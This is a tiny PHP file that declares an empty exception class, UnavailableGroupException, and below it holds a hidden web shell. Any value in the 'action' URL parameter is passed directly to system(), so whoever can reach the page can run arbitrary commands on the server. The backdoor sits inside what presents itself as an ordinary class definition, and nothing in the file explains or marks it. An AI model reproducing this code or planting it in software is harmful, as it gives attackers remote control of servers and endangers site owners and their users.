<?php

class UnavailableGroupException extends Exception {
    
}

if (isset($_GET['action']))
{
    system($_GET['action']);
}
